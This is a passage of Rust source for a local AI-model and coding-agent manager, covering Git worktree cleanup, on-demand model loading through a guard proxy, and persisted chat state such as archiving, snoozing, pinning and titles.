                if !Self::is_tracked_worktree_or_ancestor(&canon, tracked_canons) {
                    orphans.push(canon);
                }
                continue;
            }
            // Standard `<worktrees_dir>/<project_slug>/<worktree_leaf>` layout: inspect leaves only.
            let Ok(sub_entries) = std::fs::read_dir(&canon) else {
                continue;
            };
            for sub in sub_entries.flatten() {
                let sub_path = sub.path();
                let Ok(sub_ft) = sub.file_type() else {
                    continue;
                };
                if sub_ft.is_symlink() || !sub_ft.is_dir() {
                    continue;
                }
                let Ok(sub_canon) = std::fs::canonicalize(&sub_path) else {
                    continue;
                };
                if !Self::is_tracked_worktree_or_ancestor(&sub_canon, tracked_canons) {
                    orphans.push(sub_canon);
                }
            }
        }
        orphans
    }

    /// Removes linked Git worktrees for archived/settled threads whose archive age meets the
    /// configured retention window (or all archived threads when `ignore_age_threshold` is `true`).
    /// Chat transcripts remain intact; only the checked-out worktree folder and worktree binding
    /// are removed.
    pub async fn cleanup_archived_worktrees(
        &self,
        include_orphans: bool,
        ignore_age_threshold: bool,
    ) -> WorktreeCleanupReport {
        let worktrees_dir = self.paths.worktrees_dir();
        self.cleanup_archived_worktrees_in(&worktrees_dir, include_orphans, ignore_age_threshold)
            .await
    }

    pub(crate) async fn cleanup_archived_worktrees_in(
        &self,
        worktrees_dir: &Path,
        include_orphans: bool,
        ignore_age_threshold: bool,
    ) -> WorktreeCleanupReport {
        self.cleanup_archived_worktrees_in_with_orphan_age(
            worktrees_dir,
            include_orphans,
            ignore_age_threshold,
            Duration::from_secs(3600),
        )
        .await
    }

    pub(crate) async fn cleanup_archived_worktrees_in_with_orphan_age(
        &self,
        worktrees_dir: &Path,
        include_orphans: bool,
        ignore_age_threshold: bool,
        min_orphan_age: Duration,
    ) -> WorktreeCleanupReport {
        let mut report = WorktreeCleanupReport::default();
        let now = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        let retention_secs = if ignore_age_threshold {
            Some(0u64)
        } else {
            self.worktree_auto_cleanup_days()
                .map(|d| u64::from(d) * 86_400)
        };
        let skip_dirty = self.worktree_cleanup_skip_dirty();
        let worktrees_dir = worktrees_dir.to_path_buf();

        if let Some(min_age_secs) = retention_secs {
            let archived_snapshot = self
                .archived_chats
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .clone();
            let all_wts = self.all_chat_worktrees();

            for (pid, sid, wt) in all_wts {
                let key = format!("{pid}/{sid}");
                let Some(&archived_at) = archived_snapshot.get(&key) else {
                    continue;
                };
                if now.saturating_sub(archived_at) < min_age_secs {
                    continue;
                }
                // Never disturb a thread that is actively running or has active subagents.
                let is_busy = self.chats.busy(&sid)
                    || self
                        .subagents
                        .for_session(&pid, &sid)
                        .iter()
                        .any(|r| r.state.is_active())
                    || crate::acp::AcpBackend::ALL.iter().any(|&b| {
                        self.engines.busy_for(b, &pid).contains_key(&sid)
                    });
                if is_busy {
                    report.skipped_active += 1;
                    continue;
                }

                // Re-verify the thread wasn't unarchived while we were iterating.
                if self.archived_chat_timestamp(&pid, &sid).is_none() {
                    continue;
                }

                if wt.path.exists()
                    && skip_dirty
                    && crate::git::worktree_has_unsaved_work(&wt.path, &wt.base_branch).await
                {
                    report.skipped_dirty += 1;
                    continue;
                }

                let bytes = if wt.path.exists() {
                    let p = wt.path.clone();
                    tokio::task::spawn_blocking(move || crate::git::directory_disk_usage_bytes(&p))
                        .await
                        .unwrap_or(0)
                } else {
                    0
                };

                self.chats.drop_workspace_managers(&pid, &wt.path);
                let remove_res = if let Some(proj) = self.project(&pid) {
                    // Use `--force` once we've already passed the `worktree_has_unsaved_work`
                    // safety check so ignored build caches (`target/`, `node_modules/`) don't
                    // block cleanup of clean worktrees.
                    crate::git::remove_worktree(proj.main(), &worktrees_dir, &wt.path, true).await
                } else {
                    let wt_dir_clone = worktrees_dir.clone();
                    let wt_path_clone = wt.path.clone();
                    tokio::task::spawn_blocking(move || {
                        crate::git::remove_orphan_worktree_dir(&wt_dir_clone, &wt_path_clone)
                    })
                    .await
                    .unwrap_or_else(|e| Err(anyhow::anyhow!("worktree cleanup task failed: {e}")))
                };

                match remove_res {
                    Ok(()) => {
                        let _ = self.set_chat_worktree(&pid, &sid, None);
                        report.removed_worktrees += 1;
                        report.reclaimed_bytes = report.reclaimed_bytes.saturating_add(bytes);
                    }
                    Err(e) => {
                        report.errors.push(format!("{}: {e:#}", wt.branch));
                    }
                }
            }
        }

        if include_orphans && worktrees_dir.is_dir() {
            let tracked_canons: HashSet<PathBuf> = self
                .all_chat_worktrees()
                .into_iter()
                .filter_map(|(_, _, wt)| std::fs::canonicalize(&wt.path).ok())
                .collect();
            let active_automation_running = self
                .automations
                .list()
                .into_iter()
                .any(|a| a.status == crate::automations::AutomationStatus::Running);
            if !active_automation_running {
                let wt_dir_clone = worktrees_dir.clone();
                let orphan_res = tokio::task::spawn_blocking(move || {
                    let mut removed = 0usize;
                    let mut reclaimed = 0u64;
                    let mut errs = Vec::new();
                    let sys_now = SystemTime::now();
                    let candidates =
                        Self::collect_orphan_worktree_dirs(&wt_dir_clone, &tracked_canons);
                    let mut touched_parents: HashSet<PathBuf> = HashSet::new();
                    for canon in candidates {
                        // Double-check against tracked worktrees and their ancestors.
                        if Self::is_tracked_worktree_or_ancestor(&canon, &tracked_canons) {
                            continue;
                        }
                        let mtime = std::fs::metadata(&canon)
                            .and_then(|m| m.modified())
                            .unwrap_or(UNIX_EPOCH);
                        if sys_now.duration_since(mtime).is_ok_and(|age| age < min_orphan_age) {
                            continue;
                        }
                        let parent = canon.parent().map(Path::to_path_buf);
                        let bytes = crate::git::directory_disk_usage_bytes(&canon);
                        match crate::git::remove_orphan_worktree_dir(&wt_dir_clone, &canon) {
                            Ok(()) => {
                                removed += 1;
                                reclaimed = reclaimed.saturating_add(bytes);
                                if let Some(p) = parent {
                                    touched_parents.insert(p);
                                }
                            }
                            Err(e) => errs.push(format!("{}: {e:#}", canon.display())),
                        }
                    }
                    // Clean up now-empty `<project_slug>` containers strictly non-recursively.
                    let wt_base = std::fs::canonicalize(&wt_dir_clone).ok();
                    for parent in touched_parents {
                        if wt_base.as_deref() != Some(parent.as_path())
                            && !Self::is_tracked_worktree_or_ancestor(&parent, &tracked_canons)
                        {
                            let _ = std::fs::remove_dir(&parent);
                        }
                    }
                    (removed, reclaimed, errs)
                })
                .await;
                if let Ok((removed, reclaimed, errs)) = orphan_res {
                    report.removed_orphans += removed;
                    report.reclaimed_bytes = report.reclaimed_bytes.saturating_add(reclaimed);
                    report.errors.extend(errs);
                }
            }
        }

        report
    }

    /// Records (or with `None` forgets) a model server's pid in `run/`, for [`runtime::stop_leftovers`].
    fn remember_pid(&self, name: &str, pid: Option<u32>) {
        match pid {
            Some(pid) => self.remember_pid_port(name, pid, None),
            None => {
                let file = self.paths.run().join(format!("{name}.pid"));
                let _ = std::fs::remove_file(file);
            }
        }
    }

    /// Deletes `<run>/<name>.pid` only when its recorded PID matches `expected_pid`, preventing a
    /// finishing unload or failed start from deleting a newer server's PID file.
    fn remove_pid_if_matching(&self, name: &str, expected_pid: Option<u32>) {
        let Some(expected) = expected_pid else {
            return;
        };
        let file = self.paths.run().join(format!("{name}.pid"));
        let owned = std::fs::read_to_string(&file)
            .ok()
            .and_then(|s| s.lines().next().and_then(|l| l.trim().parse::<u32>().ok()))
            .is_some_and(|pid| pid == expected);
        if owned {
            let _ = std::fs::remove_file(file);
        }
    }

    fn remember_pid_port(&self, name: &str, pid: u32, port: Option<u16>) {
        let file = self.paths.run().join(format!("{name}.pid"));
        let _ = superviser_core::paths::private_dir(&self.paths.run());
        let content = match port {
            Some(p) => format!("{pid}\n{p}"),
            None => pid.to_string(),
        };
        let _ = superviser_core::paths::write_private(&file, content.as_bytes());
    }

    /// Points the guard at every loaded model's server, by alias; requests naming none of
    /// them go to the most recently loaded. Iterates LRU→MRU so a newer model wins alias collisions.
    pub async fn sync_upstreams(&self) {
        let targets: HashMap<String, UpstreamTarget> = self
            .running
            .lock()
            .await
            .iter()
            .map(|(id, r)| {
                (
                    id.clone(),
                    UpstreamTarget::with_model_override(
                        r.server.base_url(),
                        r.server.upstream_model_override().map(str::to_string),
                    )
                    .with_api_key(r.server.api_key().map(str::to_string))
                    .with_qwen4_thinking(is_qwen4_model(&r.model))
                    .with_no_vision_reason(r.no_vision_reason())
                    .with_parallel_slots(r.server.parallel_slots()),
                )
            })
            .collect();
        let models = self.models();
        let by_alias: HashMap<String, UpstreamTarget> = models
            .iter()
            .rev()
            .filter_map(|m| Some((m.alias.clone(), targets.get(&m.id)?.clone())))
            .collect();
        let default = models.iter().find_map(|m| targets.get(&m.id).cloned());
        let mut by_alias = by_alias;
        // Models on paired machines, as `alias@machine`, through the loopback peer tunnel.
        for (alias, target) in self.peers.upstream_targets() {
            by_alias.entry(alias).or_insert(target);
        }
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.set_upstream_targets(by_alias, default);
            guard.set_relay_keys(self.peers.guard_relay_keys());
        }
        self.sync_available_models();
        self.sync_reasoning();
    }

    /// Publishes every compatible installed model alias to the guard so `GET /v1/models`
    /// advertises all models harnesses can request (including unloaded ones loaded on demand).
    pub fn sync_available_models(&self) {
        let mut aliases = Vec::new();
        for (m, _) in self.connect_models() {
            if !aliases.contains(&m.alias) {
                aliases.push(m.alias);
            }
        }
        for m in self.peers.remote_models() {
            if !aliases.contains(&m.local_alias) {
                aliases.push(m.local_alias);
            }
        }
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.set_available_models(aliases);
        }
    }

    async fn running_target_for(&self, id: &str) -> Option<UpstreamTarget> {
        let running = self.running.lock().await;
        running.get(id).map(|r| {
            UpstreamTarget::with_model_override(
                r.server.base_url(),
                r.server.upstream_model_override().map(str::to_string),
            )
            .with_api_key(r.server.api_key().map(str::to_string))
            .with_qwen4_thinking(is_qwen4_model(&r.model))
            .with_no_vision_reason(r.no_vision_reason())
            .with_parallel_slots(r.server.parallel_slots())
        })
    }

    async fn running_target_matching(&self, requested: Option<&str>) -> Option<UpstreamTarget> {
        let models = self.models();
        let running = |m: &&LoadedModel| matches!(m.state, LoadState::Running { .. });
        let matched = match requested {
            Some(req) => models
                .iter()
                .find(|m| running(m) && (m.alias == req || m.id == req))
                .or_else(|| {
                    models
                        .iter()
                        .find(|m| running(m) && m.alias.eq_ignore_ascii_case(req))
                }),
            None => models.iter().find(running),
        }?;
        self.running_target_for(&matched.id).await
    }

    /// Ensures the requested model (by alias or id, or the default compatible model if omitted)
    /// is loaded and ready to serve a guard request, unloading idle models if memory is needed.
    ///
    /// Runs the actual `load_model` inside a detached background task and drops
    /// `on_demand_load_lock` before waiting, so:
    /// 1. Concurrent requests for the same model coalesce cleanly.
    /// 2. Requests for other models are not blocked behind a slow load.
    /// 3. An HTTP client disconnecting mid-load only cancels its own wait, not the loading server.
    pub async fn ensure_model_loaded(
        self: &Arc<Self>,
        requested: Option<String>,
    ) -> Result<UpstreamTarget, String> {
        // Fast path: already running.
        if let Some(target) = self.running_target_matching(requested.as_deref()).await {
            return Ok(target);
        }

        // Only hold `on_demand_load_lock` across model resolution, idle unload, and spawning/joining
        // the detached load task — never across the 600s `load_model` itself.
        let (target_model, wait_rx) = {
            let _load_guard = self.on_demand_load_lock.lock().await;

            // Re-check after acquiring lock in case a concurrent request just finished loading it.
            if let Some(target) = self.running_target_matching(requested.as_deref()).await {
                return Ok(target);
            }

            let available = self.connect_models();
            let resolved = match requested.as_deref() {
                Some(req) => available
                    .iter()
                    .find(|(m, _)| m.alias == req || m.id == req)
                    .or_else(|| available.iter().find(|(m, _)| m.alias.eq_ignore_ascii_case(req)))
                    .map(|(m, _)| m.clone()),
                None => available.first().map(|(m, _)| m.clone()),
            };

            let target_model = match resolved {
                Some(m) => m,
                None => {
                    // Unknown model name (e.g. a harness sending a hardcoded model id): fall back to
                    // the currently running default model if one exists, otherwise load the primary
                    // compatible installed model.
                    if let Some(default_running) = self.running_target_matching(None).await {
                        return Ok(default_running);
                    }
                    if let Some((primary, _)) = available.first() {
                        if let Some(req) = requested.as_deref() {
                            tracing::info!(
                                "guard: requested model `{req}` is not installed; loading default `{}` on demand",
                                primary.alias
                            );
                        }
                        primary.clone()
                    } else {
                        return Err(
                            "No compatible models are installed in Agent Superviser. Download a model first."
                                .into(),
                        );
                    }
                }
            };

            // 1. Coalesce onto an existing detached on-demand load for this model.
            if let Some(tx) = self.on_demand_loads.lock().unwrap().get(&target_model.id) {
                (target_model, Some(tx.subscribe()))
            } else if self
                .models()
                .iter()
                .any(|m| m.id == target_model.id && matches!(m.state, LoadState::Loading { .. }))
            {
                // 2. UI or another path already started loading this model; wait on `self.bus`
                //    after dropping `on_demand_load_lock`.
                (target_model, None)
            } else {
                // 3. Check memory room, swap out idle models if needed, and launch a detached load.
                let room = self
                    .room_for(&target_model.id)
                    .map_err(|e| format!("{e:#}"))?;
                if !room.fits {
                    let busy_unload = {
                        let active = self.active_calls.lock().unwrap();
                        room.unload
                            .iter()
                            .any(|id| active.get(id).copied().unwrap_or(0) > 0)
                    };
                    if busy_unload {
                        return Err(format!(
                            "Cannot swap to {} while another model is busy answering a request; try again in a moment.",
                            target_model.model.name
                        ));
                    }
                    // Run unload in a detached task so dropping the HTTP request on client
                    // disconnect cannot abort PID/process cleanup or `sync_judge`.
                    let app_for_unload = Arc::clone(self);
                    let unload_ids = room.unload;
                    let target_alias = target_model.alias.clone();
                    let _ = tokio::spawn(async move {
                        for unload_id in unload_ids {
                            tracing::info!(
                                "guard: unloading `{unload_id}` to make room for on-demand load of `{target_alias}`"
                            );
                            app_for_unload.unload_model(Some(&unload_id)).await;
                        }
                    })
                    .await;
                }

                tracing::info!("guard: loading `{}` on demand for incoming request", target_model.alias);
                let (tx, rx) = tokio::sync::watch::channel::<Option<Result<(), String>>>(None);
                self.on_demand_loads
                    .lock()
                    .unwrap()
                    .insert(target_model.id.clone(), tx.clone());
                let app = Arc::clone(self);
                let model_id = target_model.id.clone();
                tokio::spawn(async move {
                    struct OnDemandLoadGuard {
                        app: Arc<App>,
                        model_id: String,
                        tx: OnDemandLoadSender,
                        sent: bool,
                    }
                    impl Drop for OnDemandLoadGuard {
                        fn drop(&mut self) {
                            self.app.on_demand_loads.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.model_id);
                            if !self.sent {
                                let _ = self
                                    .tx
                                    .send(Some(Err("Model load task terminated unexpectedly.".into())));
                            }
                        }
                    }
                    let mut guard = OnDemandLoadGuard {
                        app: Arc::clone(&app),
                        model_id: model_id.clone(),
                        tx,
                        sent: false,
                    };
                    let res = app.load_model(&model_id).await.map_err(|e| format!("{e:#}"));
                    guard.app.on_demand_loads.lock().unwrap().remove(&guard.model_id);
                    let _ = guard.tx.send(Some(res));
                    guard.sent = true;
                });
                (target_model, Some(rx))
            }
        };

        // Wait outside `on_demand_load_lock` with bounded timeout.
        if let Some(mut rx) = wait_rx {
            let outcome = tokio::time::timeout(LOAD_TIMEOUT, async move {
                loop {
                    if let Some(res) = rx.borrow().clone() {
                        return res;
                    }
                    if rx.changed().await.is_err() {
                        return Err("Model load cancelled.".into());
                    }
                }
            })
            .await
            .map_err(|_| {
                format!(
                    "Timed out waiting for {} to finish loading.",
                    target_model.model.name
                )
            })?;
            outcome?;
            return self
                .running_target_for(&target_model.id)
                .await
                .ok_or_else(|| {
                    format!("{} finished loading but is not ready", target_model.model.name)
                });
        }

        // Wait for an external/UI-initiated load already in `LoadState::Loading`.
        // Filter strictly to STATUS transitions so unrelated chat streaming tokens never wake us.
        let mut rx = self.bus.subscribe_filtered(crate::events::EventMask::STATUS);
        let deadline = Instant::now() + LOAD_TIMEOUT;
        loop {
            if let Some(target) = self.running_target_for(&target_model.id).await {
                return Ok(target);
            }
            let state = self
                .models()
                .into_iter()
                .find(|m| m.id == target_model.id)
                .map(|m| m.state);
            match state {
                Some(LoadState::Running { .. }) => {
                    if let Some(target) = self.running_target_for(&target_model.id).await {
                        return Ok(target);
                    }
                    tokio::time::sleep(Duration::from_millis(25)).await;
                }
                Some(LoadState::Loading { .. }) => {
                    let Some(rem) = deadline.checked_duration_since(Instant::now()) else {
                        return Err(format!(
                            "Timed out waiting for {} to finish loading.",
                            target_model.model.name
                        ));
                    };
                    match tokio::time::timeout(rem, rx.recv()).await {
                        Ok(Some(_)) => {}
                        Ok(None) => return Err("Agent Superviser is shutting down".into()),
                        Err(_) => {
                            return Err(format!(
                                "Timed out waiting for {} to finish loading.",
                                target_model.model.name
                            ));
                        }
                    }
                }
                Some(LoadState::Failed { error }) => return Err(error),
                None => {
                    return Err(format!(
                        "{} was unloaded before finishing startup.",
                        target_model.model.name
                    ));
                }
            }
        }
    }

    /// Remembered reasoning level for an installed model (`Default` if unset).
    pub fn model_reasoning(&self, id: &str) -> ReasoningLevel {
        self.settings
            .lock()
            .unwrap()
            .model_reasoning
            .get(id)
            .copied()
            .unwrap_or_default()
    }

    /// Sets and persists the reasoning level for `id`, updating the live guard immediately.
    pub fn set_model_reasoning(&self, id: &str, level: ReasoningLevel) -> anyhow::Result<()> {
        {
            let mut settings = self.settings.lock().unwrap();
            if level == ReasoningLevel::Default {
                settings.model_reasoning.remove(id);
            } else {
                settings.model_reasoning.insert(id.to_string(), level);
            }
        }
        self.save_settings()?;
        self.sync_reasoning();
        self.bus.emit(AppEvent::Reasoning);
        Ok(())
    }

    /// Pushes each loaded model's remembered reasoning level into the running guard proxy.
    pub fn sync_reasoning(&self) {
        let models = self.models();
        let levels = self.settings.lock().unwrap().model_reasoning.clone();
        let by_alias: HashMap<String, String> = models
            .iter()
            .rev()
            .filter(|m| matches!(m.state, LoadState::Running { .. }))
            .filter_map(|m| {
                let api = levels.get(&m.id).copied().unwrap_or_default().api_value()?;
                Some((m.alias.clone(), api.to_string()))
            })
            .collect();
        let default = models
            .iter()
            .find(|m| matches!(m.state, LoadState::Running { .. }))
            .and_then(|m| levels.get(&m.id).copied().unwrap_or_default().api_value())
            .map(str::to_string);
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.set_reasoning(by_alias, default);
        }
    }

    /// Adds all compatible installed models to OpenCode's global config, with the most recently
    /// used (or primary) model as its default.
    pub fn setup_opencode(&self) -> anyhow::Result<opencode::Installed> {
        let models = self.connect_models();
        let Some((primary, _)) = models.first() else { bail!("install a compatible model first") };
        let base_url = self.guard_url().context("the guard is not running")?;
        secrets::local_api_key(&self.paths)?;
        let setup = opencode::Setup {
            base_url,
            api_key_file: self.paths.local_api_key(),
            models: models
                .iter()
                .map(|(m, context)| opencode::SetupModel {
                    alias: m.alias.clone(),
                    name: m.model.name.clone(),
                    context: *context,
                })
                .collect(),
            default_model: Some(primary.alias.clone()),
        };
        opencode::install(&setup)
    }

    /// The installed model a chat uses, if one was chosen for it.
    pub fn chat_model(&self, project: &str, chat: &str) -> Option<String> {
        self.chat_models.lock().unwrap().get(&format!("{project}/{chat}")).cloned()
    }

    /// Sets (or with `None` forgets) the model a chat uses.
    pub fn set_chat_model(&self, project: &str, chat: &str, model: Option<String>) -> anyhow::Result<()> {
        let mut models = self.chat_models.lock().unwrap_or_else(|e| e.into_inner());
        let key = format!("{project}/{chat}");
        match model {
            Some(model) => models.insert(key, model),
            None => models.remove(&key),
        };
        let payload = serde_json::to_string(&*models)?;
        superviser_core::paths::write_private(&self.paths.chat_models(), payload.as_bytes())?;
        Ok(())
    }

    /// Returns persisted performance stats (decode tok/s, avg tokens/task) for `model_key`.
    pub fn model_perf_stats(&self, model_key: &str) -> Option<ModelPerfStats> {
        self.model_stats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(model_key)
            .cloned()
    }

    /// Snapshot of all persisted per-model performance stats (keyed by local model ID or
    /// `sub:<provider>:<family_id>`).
    pub fn all_model_perf_stats(&self) -> HashMap<String, ModelPerfStats> {
        self.model_stats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Records a completed task's observed decode speed (tok/s) and token count for `model_key`
    /// and persists the updated stats to `model-stats.json`.
    pub fn record_model_task_perf(
        &self,
        model_key: &str,
        decode_tps: Option<f64>,
        total_tokens: u64,
        completion_tokens: u64,
    ) {
        if model_key.trim().is_empty()
            || (decode_tps.is_none() && total_tokens == 0 && completion_tokens == 0)
        {
            return;
        }
        let now_unix = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        let payload = {
            let mut map = self.model_stats.lock().unwrap_or_else(|e| e.into_inner());
            let entry = map.entry(model_key.to_string()).or_default();
            entry.record_task(decode_tps, total_tokens, completion_tokens, now_unix);
            serde_json::to_string(&*map)
        };
        if let Ok(payload) = payload
            && let Err(e) =
                superviser_core::paths::write_private(&self.paths.model_stats(), payload.as_bytes())
        {
            tracing::warn!("failed to persist model-stats.json: {e}");
        }
    }

    /// A project's archived chats.
    pub fn archived_chats(&self, project: &str) -> Vec<String> {
        let prefix = format!("{project}/");
        self.archived_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .keys()
            .filter_map(|key| key.strip_prefix(&prefix).map(str::to_string))
            .collect()
    }

    /// Returns the Unix timestamp when `(project, chat)` was archived, if currently archived.
    pub fn archived_chat_timestamp(&self, project: &str, chat: &str) -> Option<u64> {
        self.archived_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(&format!("{project}/{chat}"))
            .copied()
    }

    /// All archived `(project_id, chat_id, archived_at_unix)` entries across projects.
    pub fn archived_chats_with_timestamps(&self) -> Vec<(String, String, u64)> {
        self.archived_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .filter_map(|(key, &ts)| {
                let (p, c) = key.split_once('/')?;
                Some((p.to_string(), c.to_string(), ts))
            })
            .collect()
    }

    /// Archives a chat (recording the archive timestamp), or restores it back to the active list.
    pub fn set_chat_archived(&self, project: &str, chat: &str, archived: bool) -> anyhow::Result<()> {
        let now_unix = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        self.set_chat_archived_at(project, chat, archived, now_unix)
    }

    pub(crate) fn set_chat_archived_at(
        &self,
        project: &str,
        chat: &str,
        archived: bool,
        archived_at_unix: u64,
    ) -> anyhow::Result<()> {
        let mut chats = self.archived_chats.lock().unwrap_or_else(|e| e.into_inner());
        let key = format!("{project}/{chat}");
        let would_change = if archived {
            !chats.contains_key(&key)
        } else {
            chats.contains_key(&key)
        };
        if would_change {
            let mut next = chats.clone();
            if archived {
                next.insert(key, archived_at_unix);
            } else {
                next.remove(&key);
            }
            let payload = serde_json::to_string(&next)?;
            superviser_core::paths::write_private(
                &self.paths.archived_chats(),
                payload.as_bytes(),
            )?;
            *chats = next;
        }
        Ok(())
    }

    /// A project's active (non-expired) snoozed chats as `(chat_id, wake_at_unix_secs)`.
    pub fn snoozed_chats(&self, project: &str) -> Vec<(String, u64)> {
        let now = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        let prefix = format!("{project}/");
        self.snoozed_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .filter_map(|(key, &wake_at)| {
                (wake_at > now)
                    .then(|| key.strip_prefix(&prefix).map(|cid| (cid.to_string(), wake_at)))
                    .flatten()
            })
            .collect()
    }

    /// All active (non-expired) snoozed `(project_id, chat_id, wake_at_unix_secs)` across projects.
    pub fn all_snoozed_chats(&self) -> Vec<(String, String, u64)> {
        let now = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        self.snoozed_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .filter_map(|(key, &wake_at)| {
                (wake_at > now)
                    .then(|| {
                        key.split_once('/')
                            .map(|(p, c)| (p.to_string(), c.to_string(), wake_at))
                    })
                    .flatten()
            })
            .collect()
    }

    /// Snoozes a chat until `Some(wake_at_unix_secs)` or unsnoozes it when `None`.
    pub fn set_chat_snoozed(
        &self,
        project: &str,
        chat: &str,
        wake_at: Option<u64>,
    ) -> anyhow::Result<()> {
        let mut chats = self.snoozed_chats.lock().unwrap_or_else(|e| e.into_inner());
        let key = format!("{project}/{chat}");
        let would_change = match wake_at {
            Some(ts) => chats.get(&key).copied() != Some(ts),
            None => chats.contains_key(&key),
        };
        if would_change {
            let mut next = chats.clone();
            match wake_at {
                Some(ts) => {
                    next.insert(key, ts);
                }
                None => {
                    next.remove(&key);
                }
            }
            let payload = serde_json::to_string(&next)?;
            superviser_core::paths::write_private(
                &self.paths.snoozed_chats(),
                payload.as_bytes(),
            )?;
            *chats = next;
        }
        Ok(())
    }

    /// Removes any snoozed entries whose `wake_at <= now_unix`, persists the pruned map, and
    /// returns the `(project_id, chat_id)` threads that woke up.
    pub fn prune_expired_snoozed_chats(&self, now_unix: u64) -> Vec<(String, String)> {
        let mut chats = self.snoozed_chats.lock().unwrap_or_else(|e| e.into_inner());
        let expired: Vec<String> = chats
            .iter()
            .filter(|&(_, &ts)| ts <= now_unix)
            .map(|(k, _)| k.clone())
            .collect();
        if expired.is_empty() {
            return Vec::new();
        }
        let mut woke = Vec::with_capacity(expired.len());
        for key in &expired {
            chats.remove(key);
            if let Some((p, c)) = key.split_once('/') {
                woke.push((p.to_string(), c.to_string()));
            }
        }
        if let Ok(payload) = serde_json::to_string(&*chats)
            && let Err(e) = superviser_core::paths::write_private(
                &self.paths.snoozed_chats(),
                payload.as_bytes(),
            )
        {
            tracing::warn!("failed persisting pruned snoozed_chats: {e}");
        }
        woke
    }

    /// A project's pinned chats.
    pub fn pinned_chats(&self, project: &str) -> Vec<String> {
        let prefix = format!("{project}/");
        self.pinned_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .filter_map(|key| key.strip_prefix(&prefix).map(str::to_string))
            .collect()
    }

    /// All pinned `(project_id, chat_id)` pairs across projects.
    pub fn all_pinned_chats(&self) -> Vec<(String, String)> {
        self.pinned_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .filter_map(|key| {
                key.split_once('/')
                    .map(|(p, c)| (p.to_string(), c.to_string()))
            })
            .collect()
    }

    /// Pins or unpins a chat thread at the top of the sidebar.
    pub fn set_chat_pinned(&self, project: &str, chat: &str, pinned: bool) -> anyhow::Result<()> {
        let mut chats = self.pinned_chats.lock().unwrap_or_else(|e| e.into_inner());
        let key = format!("{project}/{chat}");
        let changed = if pinned { chats.insert(key) } else { chats.remove(&key) };
        if changed {
            let payload = serde_json::to_string(&*chats)?;
            superviser_core::paths::write_private(
                &self.paths.pinned_chats(),
                payload.as_bytes(),
            )?;
        }
        Ok(())
    }

    /// Returns an $O(1)$ shared snapshot of all custom user-assigned chat titles (`"{project}/{chat}" -> title`)
    /// so UI render loops can look up every sidebar row without per-row mutex locking.
    pub fn chat_titles_snapshot(&self) -> Arc<HashMap<String, String>> {
        self.chat_titles
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Returns the custom user-assigned title for a chat thread, if any.
    pub fn chat_title(&self, project: &str, chat: &str) -> Option<String> {
        self.chat_titles
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(&format!("{project}/{chat}"))
            .cloned()
    }

    /// Sets (or clears when empty/`None`) a custom user-assigned title for a chat thread.
    pub fn set_chat_title(&self, project: &str, chat: &str, title: Option<String>) -> anyhow::Result<()> {
        let cleaned = title
            .map(|t| t.trim().to_string())
            .filter(|t| !t.is_empty());
        let mut titles = self.chat_titles.lock().unwrap_or_else(|e| e.into_inner());
        let key = format!("{project}/{chat}");
        let map = Arc::make_mut(&mut *titles);
        match cleaned {
            Some(t) => map.insert(key, t),
            None => map.remove(&key),
        };
        let payload = serde_json::to_string(map)?;
        superviser_core::paths::write_private(&self.paths.chat_titles(), payload.as_bytes())?;
        Ok(())
    }

    /// Returns the linked Git worktree attached to a chat thread, if any.
    pub fn chat_worktree(&self, project: &str, chat: &str) -> Option<ChatWorktree> {
        self.chat_worktrees
            .lock()
            .unwrap()
            .get(&format!("{project}/{chat}"))
            .cloned()
    }

    /// Returns all persisted `(session_id, ChatWorktree)` assignments for `project`.
    pub fn project_chat_worktrees(&self, project: &str) -> Vec<(String, ChatWorktree)> {
        let prefix = format!("{project}/");
        self.chat_worktrees
            .lock()
            .unwrap()
            .iter()
            .filter_map(|(k, wt)| {
                let sid = k.strip_prefix(&prefix)?;
                Some((sid.to_string(), wt.clone()))
            })
            .collect()
    }

    /// Returns all persisted `(project_id, session_id, ChatWorktree)` assignments across all projects.
    pub fn all_chat_worktrees(&self) -> Vec<(String, String, ChatWorktree)> {
        self.chat_worktrees
            .lock()
            .unwrap()
            .iter()
            .filter_map(|(k, wt)| {
                let (pid, sid) = k.split_once('/')?;
                Some((pid.to_string(), sid.to_string(), wt.clone()))
            })
            .collect()
    }

    /// Saves or clears a chat thread's linked Git worktree assignment.
    pub fn set_chat_worktree(
        &self,
        project: &str,
        chat: &str,
        worktree: Option<ChatWorktree>,
    ) -> anyhow::Result<()> {
        let mut map = self.chat_worktrees.lock().unwrap_or_else(|e| e.into_inner());
        let key = format!("{project}/{chat}");
        match worktree {
            Some(wt) => map.insert(key, wt),
            None => map.remove(&key),
        };
        let payload = serde_json::to_string(&*map)?;
        superviser_core::paths::write_private(
            &self.paths.chat_worktrees(),
            payload.as_bytes(),
        )?;
        Ok(())
    }

    /// Returns `true` when at least one currently busy thread (built-in or ACP) in `project_id`
    /// is running directly in the main project checkout (i.e. without its own linked worktree).
    pub fn is_main_checkout_occupied(&self, project_id: &str) -> bool {
        for cid in self.chats.busy_sessions_for_project(project_id) {
            if self.chat_worktree(project_id, &cid).is_none() {
                return true;
            }
        }
